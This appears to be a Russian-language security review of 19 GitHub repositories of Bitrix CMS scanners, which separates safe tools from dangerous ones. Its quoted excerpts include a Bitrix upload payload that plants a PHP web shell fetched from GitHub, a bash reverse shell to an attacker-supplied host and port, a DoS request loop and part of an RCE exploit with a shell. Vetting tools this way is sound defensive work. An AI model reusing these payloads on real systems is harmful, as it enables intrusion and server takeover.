# 🔍 Полный анализ ВСЕХ репозиториев Bitrix-сканеров

**Всего проанализировано: 19 репозиториев**

## Сводная таблица

| # | Репозиторий | Звёзды | Язык | Статус | Вредоносный код |
|---|-------------|--------|------|--------|-----------------|
| 1 | k1rurk/check_bitrix | 102★ | Python | ⚠️ ОПАСЕН | ✅ Веб-шелл, reverse shell |
| 2 | V3kt0r39/creepytrix | 8★ | Python | ✅ БЕЗОПАСЕН | ❌ Нет |
| 3 | snk0752/quick-tricks | 25★ | Go | ⚠️ ОПАСЕН | ✅ Веб-шелл, reverse shell |
| 4 | mSnus/simple-virus-scanner | 38★ | PHP | ✅ БЕЗОПАСЕН | ❌ Нет |
| 5 | ErSilh0x/bitrixprobe | — | Python | ✅ БЕЗОПАСЕН | ❌ Нет |
| 6 | cleverg0d/bitrix-nuclei-templates | — | YAML | ✅ БЕЗОПАСЕН | ❌ Нет |
| 7 | jhonnybonny/Bitrix24DoS | 4★ | Python | ⚠️ DoS атака | ✅ DoS эксплойт |
| 8 | secware-ru/CVE-2022-43959 | — | Docs | ✅ БЕЗОПАСЕН | ❌ Только документация |
| 9 | reewardius/CVE-2025-67887 | — | PHP | ⚠️ ОПАСЕН | ✅ RCE эксплойт с shell |
| 10 | sweetpotatohack/Akuma_bitrix_audit | — | Python | ✅ БЕЗОПАСЕН | ❌ Нет |
| 11 | stderr2d0ma1n/bitrix_scan_tools | — | Bash/Python | ✅ БЕЗОПАСЕН | ❌ Нет |
| 12 | akomarskij/bitrixscan | — | Python | ✅ БЕЗОПАСЕН | ❌ Нет |
| 13 | jhonnybonny/bitrix-nuclei-templates | — | YAML | ✅ БЕЗОПАСЕН | ❌ Нет |
| 14 | natumo/Security-Filter-Exception-Bitrix | — | Docs | ✅ БЕЗОПАСЕН | ❌ Настройки WAF |
| 15 | First-John/Bitrix_Reg_Security_Fix | — | Bash | ✅ БЕЗОПАСЕН | ❌ Защитный скрипт |
| 16 | MosKon7/security-bitrix-admin-page | — | PHP | ✅ БЕЗОПАСЕН | ❌ Защитный скрипт |
| 17 | the-berlin/bitrixvm-php-hotfix | — | Bash | ✅ БЕЗОПАСЕН | ❌ PHP патч |
| 18 | MRagulin/BitrixMassScanner | 1★ | Python | ✅ БЕЗОПАСЕН | ❌ Только проверка URL |
| 19 | solo10010/HVS-Bitrix | — | Python | ✅ БЕЗОПАСЕН | ❌ Краулер скриптов |

---

## Детальный анализ каждого репозитория

---

## 1. k1rurk/check_bitrix (102★) ⚠️ ОПАСЕН

### Описание
Самый популярный сканер Bitrix. Проверяет XSS, SSRF, Open Redirect, RCE.

### ⚠️ ВРЕДОНОСНЫЙ КОД

**Файл:** `test_bitrix.py:589-599`
```python
# Загрузка веб-шелла с GitHub
files = (
    (f'bxu_files[{agent_value}][NAME]', (None,
        f'file_put_contents($_SERVER[\'DOCUMENT_ROOT\']."{self.__path_to_file}{rand_name}.php", 
        fopen("https://raw.githubusercontent.com/artyuum/simple-php-web-shell/master/index.php", "r"));')),
)
```

**Файл:** `test_bitrix.py:489-492`
```python
# Reverse shell
files = (
    (f'bxu_files[{agent_value}][NAME]',
     (None, f'system(\'/bin/bash -c "bash -i >& /dev/tcp/{self.__lhost}/{self.__lport} 0>&1"\');')),
)
```

### Полезный код
- SSRF endpoints: main.urlpreview, html_editor_action
- XSS в map.google.view, photogallery
- Open Redirect проверки
- Full Path Disclosure
- Content Spoofing

---

## 2. V3kt0r39/creepytrix (8★) ✅ БЕЗОПАСЕН

### Описание
Комплексный фреймворк с 11 модулями. Только детекция.

### Модули (663 строки main + ~5000 строк модулей)
| Модуль | Строк | Описание |
|--------|-------|----------|
| recon.py | ~200 | Версия, структура |
| info_disclosure.py | ~300 | Утечки конфигов |
| auth_bypass.py | ~250 | Обход аутентификации |
| sqli_scanner.py | 702 | SQL Injection |
| xss_scanner.py | ~400 | XSS |
| file_upload.py | ~300 | Загрузка файлов |
| rce_tester.py | 590 | RCE детекция |
| xxe_ssrf.py | 740 | XXE/SSRF |
| integration_1c.py | ~200 | 1C интеграция |
| excel_rce.py | ~300 | Excel RCE |
| api_scanner.py | ~400 | API сканер |

---

## 3. snk0752/quick-tricks (25★) ⚠️ ОПАСЕН

### Описание
Go-сканер с модульной архитектурой.

### ⚠️ ВРЕДОНОСНЫЙ КОД

**Файл:** `modules/rce/va/va.go:83-112`
```go
// Загрузка веб-шелла
uploadedFile = target + "/" + randName + ".php"
bodyReq = fmt.Sprintf(`...
file_put_contents($_SERVER['DOCUMENT_ROOT']."/%s.php", 
  fopen("https://raw.githubusercontent.com/artyuum/simple-php-web-shell/master/index.php", "r"));
...`)
```

**Файл:** `modules/rce/va/va.go:306-333`
```go
// Reverse shell
bodyReq = fmt.Sprintf(`...
system('/bin/bash -c "bash -i >& /dev/tcp/%s/%s 0>&1"');
...`)
```

### Модули Go
- ssrf/ssrf.go — SSRF через main.urlpreview, html_editor_action
- lfi/lfi.go — LFI проверки
- redirect/redirect.go — Open Redirect
- xss/xss.go — XSS
- spoofing/spoofing.go — Content Spoofing

---

## 4. mSnus/simple-virus-scanner (38★) ✅ БЕЗОПАСЕН

### Описание
PHP-сканер вирусов для Bitrix/WordPress/Joomla. Защитный инструмент.

### Паттерны обнаружения (svs.php, 634 строки)
| Паттерн | Вес | Описание |
|---------|-----|----------|
| `base64_decode` | +10 | Обфускация |
| `eval()` | +10 | Выполнение кода |
| `shell_exec()` | +50 | Команды ОС |
| `system()` | +50 | Системные вызовы |
| `php_uname` | +20 | Информация о системе |
| `gzinflate()` | +10 | Распаковка кода |
| `chr()` × N | +5-20 | Обфускация символов |
| `$_GET` в include | +50 | LFI |
| `$USER->Authorize()` | +50 | Несанкционированная авторизация |

---

## 5. ErSilh0x/bitrixprobe ✅ БЕЗОПАСЕН

### Описание
Профессиональный аудит Bitrix. SSH + HTTP проверки.

### Структура
```
bitrixprobe/
├── modes/
│   ├── audit.py          # SSH аудит сервера
│   └── pentest.py        # HTTP проверки
├── modules/
│   ├── audit_checks/
│   │   ├── detect_bitrix.py
│   │   ├── check_bitrix_vulnerabilities.py
│   │   └── enum_*.py     # Перечисление конфигов
│   └── pentest_checks/
│       ├── check_vote_cve_2022_27228.py  # Безопасная проверка CVE
│       ├── check_bitrix_bdu_2024_01501.py
│       └── detect_*.py
```

### CVE проверки
- CVE-2022-27228 (vote module RCE)
- BDU:2024-01501
- BDU:2026-04276

---

## 6. cleverg0d/bitrix-nuclei-templates ✅ БЕЗОПАСЕН

### Описание
40+ YAML-шаблонов для Nuclei.

### Шаблоны по категориям
| Категория | Файлы | Критичность |
|-----------|-------|-------------|
| RCE | RCE-bitrix-rce-vulnerabilities.yaml | Critical |
| SQLi | SQLI-bitrix-sql-injection.yaml | Critical |
| SSRF | SSRF-bitrix-ssrf-advanced.yaml (7.7KB) | High |
| XXE | XXE-bitrix-xxe-vulnerabilities.yaml | High |
| Upload | UPLOAD-bitrix-upload-vulnerabilities.yaml | High |
| LFI | LFI-bitrix-path-traversal.yaml | Critical |
| XSS | XSS-bitrix-map-google-xss.yaml | Medium |
| Info | INFO-bitrix-info-disclosure*.yaml | Low-Medium |
| CSRF | CSRF-bitrix-csrf-vulnerabilities.yaml | Medium |

---

## 7. jhonnybonny/Bitrix24DoS (4★) ⚠️ DoS АТАКА

### Описание
DoS эксплойт для Bitrix24. CVE-2023-1718.

### Код (62 строки)
```python
async def DoS(session, sessid, host, site_id, num_requests):
    for _ in range(num_requests):
        url = f"{host}/desktop_app/file.ajax.php?action=uploadfile"
        data = {
            "bxu_files[0][files][default][tmp_url]": "a:php://stdout",
        }
        # Массовая отправка запросов
```

**Вердикт:** Деструктивный инструмент, НЕ использовать.

---

## 8. secware-ru/CVE-2022-43959 ✅ БЕЗОПАСЕН

### Описание
Документация уязвимости в AD/LDAP модуле. Только README + скриншоты.

### CVE Details
- **CVE:** CVE-2022-43959
- **CVSS:** 4.9 (Medium)
- **Описание:** Пароль AD/LDAP виден в исходном коде страницы `/bitrix/admin/ldap_server_edit.php`

---

## 9. reewardius/CVE-2025-67887 ⚠️ ОПАСЕН

### Описание
RCE эксплойт для Bitrix <= 25.100.500 (Translate Module).

### ⚠️ ВРЕДОНОСНЫЙ КОД (90 строк)
```php
// Загружает архив с shell.php
@file_put_contents("rce.tar.gz", base64_decode("H4sIAAAA..."));

// Интерактивный shell
while(1) {
    print "\nbitrix-shell# ";
    curl_setopt($ch, CURLOPT_HTTPHEADER, ["C: ".base64_encode($cmd)]);
}
```

**Вердикт:** Полноценный RCE эксплойт с shell. Опасен.

---

## 10. sweetpotatohack/Akuma_bitrix_audit ✅ БЕЗОПАСЕН

### Описание
Веб-платформа для аудита Bitrix24 с GUI. Автор: AKUMA.

### Структура
```
Akuma_bitrix_audit/
├── app.py                              # Flask веб-приложение
├── bitrix24_vulnerability_scanner.py   # 815 строк, сканер
├── bitrix24_system_audit_pro.sh        # Bash аудит
└── app/
    └── report_parser.py                # Парсер отчётов
```

### Возможности сканера
- 90+ путей для проверки
- SSL/TLS анализ
- HTTP заголовки безопасности
- Определение версии Bitrix
- JSON отчёты

---

## 11. stderr2d0ma1n/bitrix_scan_tools ✅ БЕЗОПАСЕН

### Описание
Набор bash-скриптов для пентеста Bitrix.

### Файлы
| Файл | Описание |
|------|----------|
| bitrix_rce_scanner.sh | Проверка vote/uf.php, html_editor_action.php |
| bitrix_ssrf_scanner.sh | SSRF проверки |
| screener.py | Скриншоты страниц через Selenium |

---

## 12. akomarskij/bitrixscan ✅ БЕЗОПАСЕН

### Описание
Простой Python-сканер. 237 строк.

### Проверки
- Full Path Disclosure
- Admin endpoints
- Content Spoofing (mobile, image)
- Reflected XSS (photogallery_user, map.google.view)

---

## 13. jhonnybonny/bitrix-nuclei-templates ✅ БЕЗОПАСЕН

### Описание
22 YAML шаблона для Nuclei. Автор jhonnybonny.

### Шаблоны
| Файл | Описание |
|------|----------|
| bitrix-landing-rce.yaml | Детекция уязвимых версий landing модуля |
| CVE-2023-1719.yaml | CVE проверка |
| CVE-2024-4577.yaml | CVE проверка |
| CVE-2020-13483.yaml | CVE проверка |
| bitrix_excel_RCE.yaml | Excel RCE детекция |
| Bitrix_aspro_rce.yaml | Aspro RCE |
| Bitrix_LFI.yaml | LFI проверка |
| bitrix-open-redirect.yaml | Open Redirect |

---

## 14. natumo/Security-Filter-Exception-Bitrix ✅ БЕЗОПАСЕН

### Описание
Руководство по настройке исключений проактивного фильтра Bitrix.

---

## 15. First-John/Bitrix_Reg_Security_Fix ✅ БЕЗОПАСЕН

### Описание
Защитный скрипт для устранения уязвимостей в Bitrix.

### Функции
1. Блокировка демо-скриптов через .htaccess
2. Удаление пользователей bitrixsupport_* из MySQL
3. Блокировка ?register=yes через nginx

---

## 16. MosKon7/security-bitrix-admin-page ✅ БЕЗОПАСЕН

### Описание
Защита admin_settings.php от обхода авторизации.

---

## 17. the-berlin/bitrixvm-php-hotfix ✅ БЕЗОПАСЕН

### Описание
Скрипт сборки PHP 8.2.35 из исходников для BitrixVM.

### CVE
- CVE-2026-109618 (CVSS 9.2)
- CVE-2026-109619 (CVSS 9.2)

---

## 18. MRagulin/BitrixMassScanner (1★) ✅ БЕЗОПАСЕН

### Описание
Массовый сканер URL для Bitrix. 77 строк.

### Проверяемые пути
```python
admin_urls = ["/bitrix/admin/index.php", "/bitrix/admin/php_command_line.php", ...]
dangerous_urls = ["/bitrix/tools/vote/uf.php", "/bitrix/.settings.bak", ...]
```

---

## 19. solo10010/HVS-Bitrix ✅ БЕЗОПАСЕН

### Описание
Краулер для поиска самописных AJAX-скриптов в Bitrix.

### Модули
- crawler.py — Сбор URL
- spider.py — Парсинг
- main.py — CLI интерфейс

---

## Итоговые рекомендации

### ⚠️ НЕ ИСПОЛЬЗОВАТЬ (содержат вредоносный код)
1. **k1rurk/check_bitrix** — веб-шелл, reverse shell
2. **snk0752/quick-tricks** — веб-шелл, reverse shell
3. **jhonnybonny/Bitrix24DoS** — DoS атака
4. **reewardius/CVE-2025-67887** — RCE эксплойт с shell

### ✅ РЕКОМЕНДУЕТСЯ
1. **bitrix_ultimate_scanner.py** — очищенный объединённый сканер
2. **creepytrix** — комплексный безопасный фреймворк
3. **bitrixprobe** — профессиональный аудит
4. **nuclei-templates** (оба) — для CI/CD с Nuclei
5. **Akuma_bitrix_audit** — веб-GUI для аудита
6. **simple-virus-scanner** — поиск вирусов на сервере

### 📊 Статистика
- **Всего репозиториев:** 19
- **Безопасных:** 15 (79%)
- **Опасных:** 4 (21%)
- **Общий объём кода:** ~15,000 строк Python/Go/PHP/Bash
- **Nuclei шаблонов:** 62
